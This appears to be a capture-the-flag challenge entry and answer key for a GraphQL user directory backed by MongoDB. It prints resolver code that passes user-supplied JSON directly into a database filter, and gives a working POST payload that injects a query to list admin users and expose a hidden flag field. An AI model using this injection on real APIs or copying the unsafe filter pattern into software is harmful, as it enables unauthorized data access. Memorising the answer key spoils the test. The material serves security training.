# ACAP-072 — User Directory API

**Difficulty:** 3 — Professional
**Type:** offensive

## Scenario

A user directory application exposes a GraphQL API backed by MongoDB. The interface allows querying users by various search criteria and is used internally to display a list of non-admin users. An undocumented `flag` field exists on privileged user objects and is not displayed in the default frontend view.

## Vulnerability

The `resolve_users` resolver in `schema.py` deserialises the `search` GraphQL argument as raw JSON and passes the resulting dictionary directly to MongoEngine's `filter()` as keyword arguments:

```python
def resolve_users(self, info, search=None, options=None, dummy=None, is_admin=None):
    query = User.objects()
    if search:
        try:
            search_criteria = json.loads(search)
            query = query.filter(**search_criteria)
        except json.JSONDecodeError:
            pass
```

This allows an attacker to inject arbitrary MongoDB query operators (e.g. `$regex`, `$gt`) via the `search` parameter. Additionally, the `UserType` GraphQL type exposes a `flag` field, but the frontend JavaScript only queries `username` and `email`. By crafting a direct GraphQL query that explicitly requests the `flag` field and targets admin users, the flag stored on the `admin2` account is revealed. The two vulnerabilities can be combined: NoSQL operator injection to bypass the default email-domain filter, and field selection to expose the hidden `flag` field.

## Attack Path

1. Send a POST request to `/api/users` with a JSON body containing a GraphQL query that requests the `flag` field and filters for admin users:
   ```
   POST /api/users HTTP/1.1
   Content-Type: application/json

   {
     "query": "query { users(search: \"{\\\"is_admin\\\": true}\") { username email flag } }"
   }
   ```
2. The `search` value `{"is_admin": true}` is deserialised and passed to `User.objects().filter(is_admin=True)`, returning all admin users including `admin2`.
3. The response includes the `flag` field value from the `admin2` document:
   ```json
   {"users": [{"username": "admin2", "email": "admin2@goodyoutriedsomethingelse.com", "flag": "<flag_value>"}]}
   ```

## Flag Location

The flag is stored in the `flag` field of the `admin2` MongoDB document (set from the `SECRET_FLAG` environment variable at startup) and returned in the `flag` field of the GraphQL response to `/api/users`.
